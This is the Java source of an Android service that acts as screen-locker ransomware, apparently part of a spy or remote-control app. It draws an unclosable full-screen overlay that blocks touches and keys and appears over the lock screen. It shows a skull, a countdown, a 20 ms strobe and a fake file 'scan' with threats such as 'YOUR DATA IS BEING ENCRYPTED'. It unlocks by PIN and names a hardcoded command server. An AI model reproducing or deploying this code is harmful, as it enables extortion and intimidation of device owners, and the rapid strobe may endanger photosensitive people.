package com.delta.xp;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.animation.ValueAnimator;
import android.view.Gravity;
import android.view.KeyEvent;
import android.view.View;
import android.view.ViewGroup;
import android.view.WindowManager;
import android.view.animation.AccelerateDecelerateInterpolator;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import androidx.core.app.NotificationCompat;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.File;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.Random;

public class LockOverlayService extends Service {
    public static final String ACTION_LOCK   = "com.delta.xp.ACTION_LOCK";
    public static final String ACTION_UNLOCK = "com.delta.xp.ACTION_UNLOCK";
    public static final String ACTION_RANSOM = "com.delta.xp.ACTION_RANSOM";
    public static final String EXTRA_MESSAGE = "lock_message";
    public static final String EXTRA_PIN     = "lock_pin";
    public static final String EXTRA_VIDEO   = "ransom_video_path";

    private static final String SERVER = "http://lalalucuu.alannxd.my.id:3005";
    private static final String CHANNEL = "LockOverlayChannel";
    private static final int NID = 99;
    private static final int INITIAL_TIMER_SECONDS = 3600;

    // Dark Horror Theme
    private static final String COLOR_BG_DEEP = "#0A0000";
    private static final String COLOR_BG_MID = "#0D0000";
    private static final String COLOR_SURFACE = "#1A0000";
    private static final String COLOR_SURFACE_LIGHT = "#220000";
    private static final String COLOR_BORDER = "#40FF0000";
    private static final String COLOR_BORDER_GLOW = "#60FF0000";
    private static final String COLOR_PRIMARY = "#FF0000";
    private static final String COLOR_PRIMARY_GLOW = "#FF2222";
    private static final String COLOR_PRIMARY_DARK = "#880000";
    private static final String COLOR_TEXT_PRIMARY = "#FF4444";
    private static final String COLOR_TEXT_SECONDARY = "#CC3333";
    private static final String COLOR_TEXT_DIM = "#882222";
    private static final String COLOR_WARNING = "#FF0000";
    private static final String COLOR_GLOW_PRIMARY = "#30FF0000";
    private static final String COLOR_GLOW_SECONDARY = "#15FF0000";
    private static final String COLOR_TERMINAL = "#33FF33";

    private WindowManager wm;
    private FrameLayout overlayRoot;
    private FrameLayout contentContainer;
    private LinearLayout mainContent;
    private Handler uiHandler, chatHandler, strobeHandler, timerHandler, terminalHandler;
    private Runnable chatRunnable, strobeRunnable, timerRunnable, terminalRunnable;
    private String pin = "1234", deviceId = "";
    private boolean strobeActive = false;
    private BroadcastReceiver chatReceiver;
    private List<String> chatMessages = new ArrayList<>();
    private ValueAnimator glowAnimator, borderPulseAnimator, textPulseAnimator;
    private View glowOverlay, borderGlowView;
    private TextView tvTimer, tvStatusLine, tvTerminal, tvMessage;
    private TextView tvSkull;
    private int remainingSeconds = INITIAL_TIMER_SECONDS;
    private boolean timerRunning = true;
    private Random random = new Random();
    private List<String> scaryMessages = new ArrayList<>();
    private List<String> scanFiles = new ArrayList<>();
    private int scanIndex = 0;
    private StringBuilder terminalBuffer = new StringBuilder();

    @Override
    public void onCreate() {
        super.onCreate();
        uiHandler = new Handler(Looper.getMainLooper());
        chatHandler = new Handler(Looper.getMainLooper());
        strobeHandler = new Handler(Looper.getMainLooper());
        timerHandler = new Handler(Looper.getMainLooper());
        terminalHandler = new Handler(Looper.getMainLooper());
        
        initScaryMessages();
        initScanFiles();
        
        createNotificationChannel();
        startForeground(NID, buildNotification());
        registerChatReceiver();
        deviceId = readDeviceId();

        SharedPreferences prefs = getSharedPreferences("SpyPrefs", MODE_PRIVATE);
        if (prefs.getBoolean("isLocked", false)) {
            String msg = prefs.getString("lockMessage", "YOUR DEVICE HAS BEEN LOCKED");
            pin = prefs.getString("lockPin", "1234");
            remainingSeconds = prefs.getInt("timerSeconds", INITIAL_TIMER_SECONDS);
            showOverlay(msg);
            startStrobe();
            startTimer();
            startTerminalScan();
        }
    }

    private void initScaryMessages() {
        scaryMessages.add("> SYSTEM BREACH DETECTED");
        scaryMessages.add("> ACCESS REVOKED PERMANENTLY");
        scaryMessages.add("> YOUR DATA IS BEING ENCRYPTED");
        scaryMessages.add("> DO NOT ATTEMPT TO UNLOCK");
        scaryMessages.add("> BACKUP NOT AVAILABLE");
        scaryMessages.add("> SESSION TERMINATED");
        scaryMessages.add("> UNAUTHORIZED ACCESS LOGGED");
        scaryMessages.add("> DEVICE COMPROMISED");
        scaryMessages.add("> ALL FILES ARE BEING SCANNED");
        scaryMessages.add("> LOCKDOWN INITIATED");
        scaryMessages.add("> NO RECOVERY POSSIBLE");
        scaryMessages.add("> SYSTEM PURGE SCHEDULED");
        scaryMessages.add("> IDENTITY CONFIRMED - TARGET LOCKED");
        scaryMessages.add("> DATA EXFILTRATION IN PROGRESS");
        scaryMessages.add("> SECURITY PROTOCOL OVERRIDDEN");
    }

    private void initScanFiles() {
        // Real paths that exist on Android
        scanFiles.add("/storage/emulated/0/Download/");
        scanFiles.add("/storage/emulated/0/Android/");
        scanFiles.add("/storage/emulated/0/DCIM/");
        scanFiles.add("/storage/emulated/0/Pictures/");
        scanFiles.add("/storage/emulated/0/Music/");
        scanFiles.add("/storage/emulated/0/Movies/");
        scanFiles.add("/storage/emulated/0/Documents/");
        scanFiles.add("/sdcard/Download/");
        scanFiles.add("/sdcard/Android/");
        scanFiles.add("/sdcard/DCIM/");
        scanFiles.add("/storage/self/primary/");
        scanFiles.add("/data/data/");
        scanFiles.add("/mnt/sdcard/");
    }

    private void registerChatReceiver() {
        chatReceiver = new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                // No chat functionality needed
            }
        };
        IntentFilter filter = new IntentFilter("com.delta.xp.CHAT_MESSAGE");
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            registerReceiver(chatReceiver, filter, Context.RECEIVER_NOT_EXPORTED);
        } else {
            registerReceiver(chatReceiver, filter);
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent == null) return START_STICKY;
        String action = intent.getAction();
        if (ACTION_LOCK.equals(action)) {
            String msg = intent.getStringExtra(EXTRA_MESSAGE);
            String p = intent.getStringExtra(EXTRA_PIN);
            if (msg == null) msg = "YOUR DEVICE HAS BEEN LOCKED";
            if (p == null) p = "1234";
            pin = p;
            remainingSeconds = INITIAL_TIMER_SECONDS;
            saveLockState(msg, p, true, remainingSeconds);
            showOverlay(msg);
            startStrobe();
            startTimer();
            startTerminalScan();
        } else if (ACTION_UNLOCK.equals(action)) {
            saveLockState("", "", false, 0);
            stopStrobe();
            stopTimer();
            stopTerminalScan();
            hideOverlay();
            stopSelf();
        }
        return START_STICKY;
    }

    private void startStrobe() {
        strobeActive = true;
        strobeRunnable = new Runnable() {
            boolean on = false;
            @Override
            public void run() {
                if (!strobeActive) return;
                Intent i = new Intent("com.delta.xp.STROBE_ACTION");
                i.putExtra("command", on ? "start" : "stop");
                sendBroadcast(i);
                on = !on;
                strobeHandler.postDelayed(this, 20);
            }
        };
        strobeHandler.post(strobeRunnable);
    }

    private void stopStrobe() {
        strobeActive = false;
        if (strobeHandler != null && strobeRunnable != null) {
            strobeHandler.removeCallbacks(strobeRunnable);
        }
        Intent i = new Intent("com.delta.xp.STROBE_ACTION");
        i.putExtra("command", "stop");
        sendBroadcast(i);
    }

    private void startTimer() {
        timerRunning = true;
        timerRunnable = new Runnable() {
            @Override
            public void run() {
                if (!timerRunning) return;
                if (remainingSeconds > 0) {
                    remainingSeconds--;
                    updateTimerDisplay();
                    saveTimerToPrefs(remainingSeconds);
                    timerHandler.postDelayed(this, 1000);
                } else {
                    // Timer expired - show permanent lock message
                    if (tvMessage != null) {
                        tvMessage.setText("PERMANENT LOCK ACTIVATED\nDATA PURGE INITIATED");
                        tvMessage.setTextColor(Color.parseColor(COLOR_PRIMARY));
                    }
                }
            }
        };
        timerHandler.post(timerRunnable);
    }

    private void stopTimer() {
        timerRunning = false;
        if (timerHandler != null && timerRunnable != null) {
            timerHandler.removeCallbacks(timerRunnable);
        }
    }

    private void updateTimerDisplay() {
        if (tvTimer != null) {
            int hours = remainingSeconds / 3600;
            int minutes = (remainingSeconds % 3600) / 60;
            int seconds = remainingSeconds % 60;
            String timeStr = String.format(Locale.getDefault(), "%02d:%02d:%02d", hours, minutes, seconds);
            tvTimer.setText("LOCK REMAINING: " + timeStr);
        }
    }

    private void saveTimerToPrefs(int seconds) {
        getSharedPreferences("SpyPrefs", MODE_PRIVATE).edit().putInt("timerSeconds", seconds).apply();
    }

    // ── TERMINAL SCAN ──
    private void startTerminalScan() {
        scanIndex = 0;
        terminalBuffer = new StringBuilder();
        terminalRunnable = new Runnable() {
            @Override
            public void run() {
                if (!timerRunning) return;
                if (scanIndex < 50) {
                    addTerminalLine();
                    scanIndex++;
                    terminalHandler.postDelayed(this, 150);
                } else {
                    // Start random scary messages
                    if (random.nextBoolean()) {
                        addScaryMessage();
                    }
                    terminalHandler.postDelayed(this, 2000);
                }
            }
        };
        terminalHandler.post(terminalRunnable);
    }

    private void stopTerminalScan() {
        if (terminalHandler != null && terminalRunnable != null) {
            terminalHandler.removeCallbacks(terminalRunnable);
        }
    }

    private void addTerminalLine() {
        if (tvTerminal == null) return;
        
        String path = scanFiles.get(random.nextInt(scanFiles.size()));
        String[] extensions = {".jpg", ".png", ".mp4", ".mp3", ".pdf", ".doc", ".apk", ".zip", ".txt", ".db", ".xml", ".json"};
        String ext = extensions[random.nextInt(extensions.length)];
        int fileCount = 100 + random.nextInt(900);
        
        String line = String.format("LOCK: %s%d files%s", path, fileCount, ext);
        
        if (terminalBuffer.length() > 0) {
            terminalBuffer.append("\n");
        }
        terminalBuffer.append(line);
        
        // Keep last 30 lines
        String[] lines = terminalBuffer.toString().split("\n");
        if (lines.length > 30) {
            StringBuilder sb = new StringBuilder();
            for (int i = lines.length - 30; i < lines.length; i++) {
                if (sb.length() > 0) sb.append("\n");
                sb.append(lines[i]);
            }
            terminalBuffer = new StringBuilder();
            terminalBuffer.append(sb.toString());
        }
        
        tvTerminal.setText(terminalBuffer.toString());
        
        // Auto scroll to bottom
        if (tvTerminal.getParent() instanceof ScrollView) {
            ((ScrollView) tvTerminal.getParent()).post(() -> 
                ((ScrollView) tvTerminal.getParent()).fullScroll(ScrollView.FOCUS_DOWN));
        }
    }

    private void addScaryMessage() {
        if (tvTerminal == null) return;
        String msg = scaryMessages.get(random.nextInt(scaryMessages.size()));
        
        if (terminalBuffer.length() > 0) {
            terminalBuffer.append("\n");
        }
        terminalBuffer.append(msg);
        
        String[] lines = terminalBuffer.toString().split("\n");
        if (lines.length > 30) {
            StringBuilder sb = new StringBuilder();
            for (int i = lines.length - 30; i < lines.length; i++) {
                if (sb.length() > 0) sb.append("\n");
                sb.append(lines[i]);
            }
            terminalBuffer = new StringBuilder();
            terminalBuffer.append(sb.toString());
        }
        
        tvTerminal.setText(terminalBuffer.toString());
        
        if (tvTerminal.getParent() instanceof ScrollView) {
            ((ScrollView) tvTerminal.getParent()).post(() -> 
                ((ScrollView) tvTerminal.getParent()).fullScroll(ScrollView.FOCUS_DOWN));
        }
    }

    // ── OVERLAY UI ──
    private void showOverlay(String message) {
        if (wm == null) wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        hideOverlay();

        overlayRoot = new FrameLayout(this);
        overlayRoot.setFocusable(true);
        overlayRoot.setFocusableInTouchMode(true);
        overlayRoot.setOnKeyListener((v, keyCode, event) -> true);
        overlayRoot.setOnTouchListener((v, e) -> true);

        // Layer 1: Deep Background
        View bgLayer = new View(this);
        bgLayer.setBackgroundColor(Color.parseColor(COLOR_BG_DEEP));
        overlayRoot.addView(bgLayer, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT));

        // Layer 2: Ambient glow
        glowOverlay = new View(this);
        glowOverlay.setBackgroundColor(Color.parseColor(COLOR_GLOW_PRIMARY));
        FrameLayout.LayoutParams glowParams = new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT);
        overlayRoot.addView(glowOverlay, glowParams);
        
        glowAnimator = ValueAnimator.ofFloat(0.05f, 0.35f);
        glowAnimator.setDuration(800);
        glowAnimator.setRepeatCount(ValueAnimator.INFINITE);
        glowAnimator.setRepeatMode(ValueAnimator.REVERSE);
        glowAnimator.setInterpolator(new AccelerateDecelerateInterpolator());
        glowAnimator.addUpdateListener(anim -> glowOverlay.setAlpha((float) anim.getAnimatedValue()));
        glowAnimator.start();

        // Layer 3: Border glow
        borderGlowView = new View(this);
        borderGlowView.setBackgroundColor(Color.parseColor(COLOR_GLOW_SECONDARY));
        FrameLayout.LayoutParams borderParams = new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT);
        borderParams.setMargins(dp(6), dp(6), dp(6), dp(6));
        overlayRoot.addView(borderGlowView, borderParams);
        
        borderPulseAnimator = ValueAnimator.ofFloat(0f, 0.7f);
        borderPulseAnimator.setDuration(600);
        borderPulseAnimator.setRepeatCount(ValueAnimator.INFINITE);
        borderPulseAnimator.setRepeatMode(ValueAnimator.REVERSE);
        borderPulseAnimator.addUpdateListener(anim -> borderGlowView.setAlpha((float) anim.getAnimatedValue()));
        borderPulseAnimator.start();

        // Layer 4: Main content
        contentContainer = new FrameLayout(this);
        contentContainer.setBackgroundColor(Color.parseColor(COLOR_BG_MID));
        GradientDrawable containerBg = new GradientDrawable();
        containerBg.setCornerRadius(dp(24));
        containerBg.setColor(Color.parseColor(COLOR_BG_MID));
        containerBg.setStroke(dp(2), Color.parseColor(COLOR_BORDER_GLOW));
        contentContainer.setBackground(containerBg);
        FrameLayout.LayoutParams containerParams = new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.MATCH_PARENT);
        containerParams.setMargins(dp(12), dp(12), dp(12), dp(12));
        overlayRoot.addView(contentContainer, containerParams);

        ScrollView scroll = new ScrollView(this);
        mainContent = new LinearLayout(this);
        mainContent.setOrientation(LinearLayout.VERTICAL);
        mainContent.setPadding(dp(24), dp(40), dp(24), dp(32));
        mainContent.setGravity(Gravity.CENTER_HORIZONTAL);

        // ── SKULL ICON ──
        tvSkull = new TextView(this);
        tvSkull.setText("☠");
        tvSkull.setTextSize(80);
        tvSkull.setTextColor(Color.parseColor(COLOR_PRIMARY));
        tvSkull.setGravity(Gravity.CENTER);
        tvSkull.setShadowLayer(25, 0, 0, Color.parseColor(COLOR_PRIMARY));
        tvSkull.setPadding(0, 0, 0, dp(12));
        
        // Skull pulse animation
        ValueAnimator skullPulse = ValueAnimator.ofFloat(0.6f, 1.0f);
        skullPulse.setDuration(600);
        skullPulse.setRepeatCount(ValueAnimator.INFINITE);
        skullPulse.setRepeatMode(ValueAnimator.REVERSE);
        skullPulse.addUpdateListener(anim -> tvSkull.setScaleX((float) anim.getAnimatedValue()));
        skullPulse.addUpdateListener(anim -> tvSkull.setScaleY((float) anim.getAnimatedValue()));
        skullPulse.start();
        mainContent.addView(tvSkull);

        // ── STATUS LINE ──
        tvStatusLine = new TextView(this);
        tvStatusLine.setText("> HOLOW EXECUTION");
        tvStatusLine.setTextSize(11);
        tvStatusLine.setTextColor(Color.parseColor(COLOR_PRIMARY));
        tvStatusLine.setTypeface(Typeface.MONOSPACE);
        tvStatusLine.setGravity(Gravity.CENTER);
        tvStatusLine.setPadding(0, 0, 0, dp(16));
        mainContent.addView(tvStatusLine);

        // ── MESSAGE ──
        tvMessage = new TextView(this);
        tvMessage.setText(message);
        tvMessage.setTextSize(18);
        tvMessage.setTextColor(Color.parseColor(COLOR_PRIMARY_GLOW));
        tvMessage.setTypeface(Typeface.create("sans-serif-medium", Typeface.BOLD));
        tvMessage.setGravity(Gravity.CENTER);
        tvMessage.setPadding(0, 0, 0, dp(16));
        tvMessage.setShadowLayer(10, 0, 0, Color.parseColor(COLOR_PRIMARY));
        mainContent.addView(tvMessage);

        // ── TIMER ──
        tvTimer = new TextView(this);
        tvTimer.setText("LOCK REMAINING: 01:00:00");
        tvTimer.setTextSize(20);
        tvTimer.setTextColor(Color.parseColor(COLOR_WARNING));
        tvTimer.setTypeface(Typeface.MONOSPACE);
        tvTimer.setGravity(Gravity.CENTER);
        tvTimer.setPadding(0, 0, 0, dp(16));
        tvTimer.setShadowLayer(8, 0, 0, Color.parseColor(COLOR_PRIMARY));
        mainContent.addView(tvTimer);

        // ── TERMINAL PANEL ──
        LinearLayout terminalPanel = new LinearLayout(this);
        terminalPanel.setOrientation(LinearLayout.VERTICAL);
        terminalPanel.setBackground(createTerminalBackground());
        terminalPanel.setPadding(dp(14), dp(10), dp(14), dp(10));
        
        TextView terminalLabel = new TextView(this);
        terminalLabel.setText("> SCAN IN PROGRESS");
        terminalLabel.setTextSize(9);
        terminalLabel.setTextColor(Color.parseColor(COLOR_TERMINAL));
        terminalLabel.setTypeface(Typeface.MONOSPACE);
        terminalLabel.setPadding(0, 0, 0, dp(6));
        terminalPanel.addView(terminalLabel);
        
        // Terminal scroll view
        ScrollView terminalScroll = new ScrollView(this);
        terminalScroll.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(200)));
        
        tvTerminal = new TextView(this);
        tvTerminal.setText("INITIALIZING SCAN...\n");
        tvTerminal.setTextSize(10);
        tvTerminal.setTextColor(Color.parseColor(COLOR_TERMINAL));
        tvTerminal.setTypeface(Typeface.MONOSPACE);
        tvTerminal.setPadding(dp(6), dp(4), dp(6), dp(4));
        tvTerminal.setLineSpacing(4, 1f);
        terminalScroll.addView(tvTerminal);
        terminalPanel.addView(terminalScroll);
        
        mainContent.addView(terminalPanel);

        // ── HOLOW FOOTER ──
        TextView footer = new TextView(this);
        footer.setText("— HOLOW EXECUTION —");
        footer.setTextSize(10);
        footer.setTextColor(Color.parseColor(COLOR_TEXT_DIM));
        footer.setTypeface(Typeface.MONOSPACE);
        footer.setGravity(Gravity.CENTER);
        footer.setPadding(0, dp(20), 0, 0);
        mainContent.addView(footer);

        scroll.addView(mainContent);
        contentContainer.addView(scroll);

        int type = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                : WindowManager.LayoutParams.TYPE_SYSTEM_OVERLAY;

        WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                type,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                        | WindowManager.LayoutParams.FLAG_FULLSCREEN
                        | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                        | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD
                        | WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
                        | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON,
                PixelFormat.TRANSLUCENT);
        params.gravity = Gravity.TOP | Gravity.START;

        try {
            wm.addView(overlayRoot, params);
        } catch (Exception e) {
            e.printStackTrace();
        }

        updateTimerDisplay();
    }

    private GradientDrawable createTerminalBackground() {
        GradientDrawable gd = new GradientDrawable();
        gd.setCornerRadius(dp(12));
        gd.setColor(Color.parseColor("#0A0A0A"));
        gd.setStroke(dp(1), Color.parseColor("#33FF33"));
        return gd;
    }

    private GradientDrawable createCardBackground() {
        GradientDrawable gd = new GradientDrawable();
        gd.setCornerRadius(dp(16));
        gd.setColor(Color.parseColor(COLOR_SURFACE));
        gd.setStroke(dp(1), Color.parseColor(COLOR_BORDER));
        return gd;
    }

    private void hideOverlay() {
        if (glowAnimator != null) glowAnimator.cancel();
        if (borderPulseAnimator != null) borderPulseAnimator.cancel();
        if (chatHandler != null && chatRunnable != null) chatHandler.removeCallbacks(chatRunnable);
        if (terminalHandler != null && terminalRunnable != null) terminalHandler.removeCallbacks(terminalRunnable);
        if (overlayRoot != null && wm != null) {
            try { wm.removeView(overlayRoot); } catch (Exception ignored) {}
            overlayRoot = null;
        }
        contentContainer = null;
        mainContent = null;
    }

    private String readDeviceId() {
        try {
            SharedPreferences prefs = getSharedPreferences("FlutterSharedPreferences", MODE_PRIVATE);
            return prefs.getString("flutter.target_id", "");
        } catch (Exception e) { return ""; }
    }

    private void saveLockState(String msg, String code, boolean locked, int timerSec) {
        getSharedPreferences("SpyPrefs", MODE_PRIVATE).edit()
                .putBoolean("isLocked", locked)
                .putString("lockMessage", msg)
                .putString("lockPin", code)
                .putInt("timerSeconds", timerSec)
                .apply();
    }

    private int dp(int px) {
        return (int) (px * getResources().getDisplayMetrics().density);
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(CHANNEL, "Lock Service", NotificationManager.IMPORTANCE_HIGH);
            ch.setSound(null, null);
            ch.setShowBadge(false);
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL)
                .setContentTitle("☠ DEVICE LOCKED")
                .setContentText("HOLOW EXECUTION")
                .setSmallIcon(android.R.drawable.ic_lock_lock)
                .setPriority(NotificationCompat.PRIORITY_MAX)
                .setOngoing(true)
                .build();
    }

    @Override
    public void onDestroy() {
        stopStrobe();
        stopTimer();
        stopTerminalScan();
        hideOverlay();
        if (chatReceiver != null) unregisterReceiver(chatReceiver);
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}